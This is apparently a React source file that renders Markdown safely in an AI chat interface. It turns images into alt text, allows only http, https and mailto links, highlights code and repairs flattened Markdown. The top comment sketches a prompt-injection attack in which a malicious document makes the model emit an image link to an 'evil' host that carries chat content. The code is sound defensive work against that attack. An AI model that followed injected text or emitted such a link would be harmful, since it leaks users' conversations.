// Markdown rendering that cannot exfiltrate data: images are rendered
// as alt text (never fetched), and links only allow http/https/mailto
// with rel="noopener noreferrer". A malicious document therefore
// cannot make the model emit ![x](https://evil/?d=secret) and leak
// chat content through an image request. CSP img-src is defence in
// depth on top of this.

const TOKEN_PATTERN =
  /(\/\/[^\n]*|#[^\n]*|\/\*[\s\S]*?\*\/)|("(?:\\.|[^"\\])*"|'(?:\\.|[^'\\])*'|`(?:\\.|[^`\\])*`)|\b(const|let|var|function|return|if|else|for|while|class|import|from|export|async|await|new|def|print|True|False|None|true|false|null)\b|\b(\d+(?:\.\d+)?)\b/g;

function highlightCode(code) {
  const parts = [];
  let lastIndex = 0;
  let match;
  TOKEN_PATTERN.lastIndex = 0;
  while ((match = TOKEN_PATTERN.exec(code)) !== null) {
    if (match.index > lastIndex) parts.push(code.slice(lastIndex, match.index));
    const kind = match[1] ? 'comment' : match[2] ? 'string' : match[3] ? 'keyword' : 'number';
    parts.push(
      <span key={`${match.index}-${kind}`} className={`code-token-${kind}`}>
        {match[0]}
      </span>
    );
    lastIndex = match.index + match[0].length;
  }
  if (lastIndex < code.length) parts.push(code.slice(lastIndex));
  return parts;
}

export const safeMarkdownComponents = {
  img: ({ alt }) => <span>{alt ? `[image: ${alt}]` : '[image]'}</span>,
  a: ({ href, children }) => {
    const safe = /^(https?:|mailto:)/i.test(href || '');
    if (!safe) return <span>{children}</span>;
    return (
      <a href={href} target="_blank" rel="noopener noreferrer">
        {children}
      </a>
    );
  },
  pre: ({ children }) => <div className="code-block">{children}</div>,
  code: ({ className, children }) => {
    const code = String(children ?? '').replace(/\n$/, '');
    const language = /language-([\w-]+)/.exec(className || '')?.[1];
    if (!language && !code.includes('\n')) return <code className="inline-code">{code}</code>;
    return (
      <pre className="code-block-pre">
        {language && <span className="code-language">{language}</span>}
        <code>{highlightCode(code)}</code>
      </pre>
    );
  },
  table: ({ children }) => (
    <div className="markdown-table-wrap">
      <table>{children}</table>
    </div>
  ),
};

/**
 * Older indexed chunks had their line breaks flattened during
 * chunking, so a Markdown excerpt can arrive as one line containing
 * raw ### and ** marks. Restore only structural breaks that are
 * unambiguous (before headings, and after a heading title that runs
 * into bold text or a list) without rewriting the source words.
 * Text that already has line structure is returned unchanged.
 */
export function restoreFlattenedMarkdown(text) {
  const value = String(text || '');
  if (!value.includes('#') && !value.includes('**')) return value;
  if ((value.match(/\n/g) || []).length >= 2) return value;
  return value
    .replace(/\s+(#{1,6}\s+)/g, '\n\n$1')
    .replace(/(#{1,6}\s+[^#*\n]{2,80}?)\s+(\*\*)/g, '$1\n\n$2')
    .replace(/(#{1,6}\s+[^#*\n]{2,80}?)\s+([-*]\s+[A-Z])/g, '$1\n\n$2')
    .trim();
}
